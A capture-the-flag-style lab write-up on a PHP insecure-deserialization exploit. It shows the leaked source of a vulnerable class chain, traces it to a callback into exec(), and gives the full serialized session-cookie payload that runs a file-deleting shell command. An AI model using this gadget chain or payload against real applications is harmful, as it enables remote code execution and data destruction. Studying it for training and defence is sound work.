# Lab 09 – Developing a Custom Gadget Chain for PHP Deserialization

**Difficulty:** Expert  
**Topic:** Insecure Deserialization  
**Goal:** Delete `/home/carlos/morale.txt` via RCE through a custom PHP deserialization gadget chain

---

## Summary

The session cookie is a PHP-serialized `User` object (base64-encoded). A Vim backup file at `/cgi-bin/libs/CustomTemplate.php~` exposes four classes whose interactions form a complete RCE gadget chain. By crafting a malicious `CustomTemplate` serialized object and injecting it as the session cookie, `exec("rm /home/carlos/morale.txt")` fires during deserialization — before the app even reads the object.

---

## Source Code Disclosure

**`/cgi-bin/libs/CustomTemplate.php~`** (Vim backup file)

```php
class CustomTemplate {
    private $default_desc_type;
    private $desc;
    public $product;

    public function __wakeup() {
        $this->build_product();
    }
    private function build_product() {
        $this->product = new Product($this->default_desc_type, $this->desc);
    }
}

class Product {
    public function __construct($default_desc_type, $desc) {
        $this->desc = $desc->$default_desc_type;   // <-- property access on $desc
    }
}

class DefaultMap {
    private $callback;
    public function __get($name) {
        return call_user_func($this->callback, $name);  // <-- arbitrary call
    }
}
```

---

## Gadget Chain

```
unserialize(cookie)
  → CustomTemplate::__wakeup()
    → build_product()
      → new Product("rm /home/carlos/morale.txt", DefaultMap{callback="exec"})
        → $desc->{"rm /home/carlos/morale.txt"}
          → DefaultMap::__get("rm /home/carlos/morale.txt")
            → call_user_func("exec", "rm /home/carlos/morale.txt")
              → exec("rm /home/carlos/morale.txt")  💥 RCE
```

**Trigger:** `Product::__construct` does `$desc->$default_desc_type`. When `$desc` is a `DefaultMap`, any property access that PHP can't resolve calls `__get($name)` with the property name. Setting `$default_desc_type` to the shell command means `__get` receives the command string as `$name` and passes it to `call_user_func($callback, $name)`.

---

## Serialized Payload

PHP private fields serialize with null-byte prefix: `\x00ClassName\x00fieldName`.

```
O:14:"CustomTemplate":2:{
  s:33:"\x00CustomTemplate\x00default_desc_type";
  s:26:"rm /home/carlos/morale.txt";
  s:20:"\x00CustomTemplate\x00desc";
  O:10:"DefaultMap":1:{
    s:20:"\x00DefaultMap\x00callback";
    s:4:"exec";
  }
}
```

Base64-encoded and URL-encoded, then sent as the `session` cookie. The app returns HTTP 500 ("Invalid user") but `exec()` has already fired.

---

## Solve Script

```
python solve.py <LAB_URL>
```

Pure Python — no external tools needed.
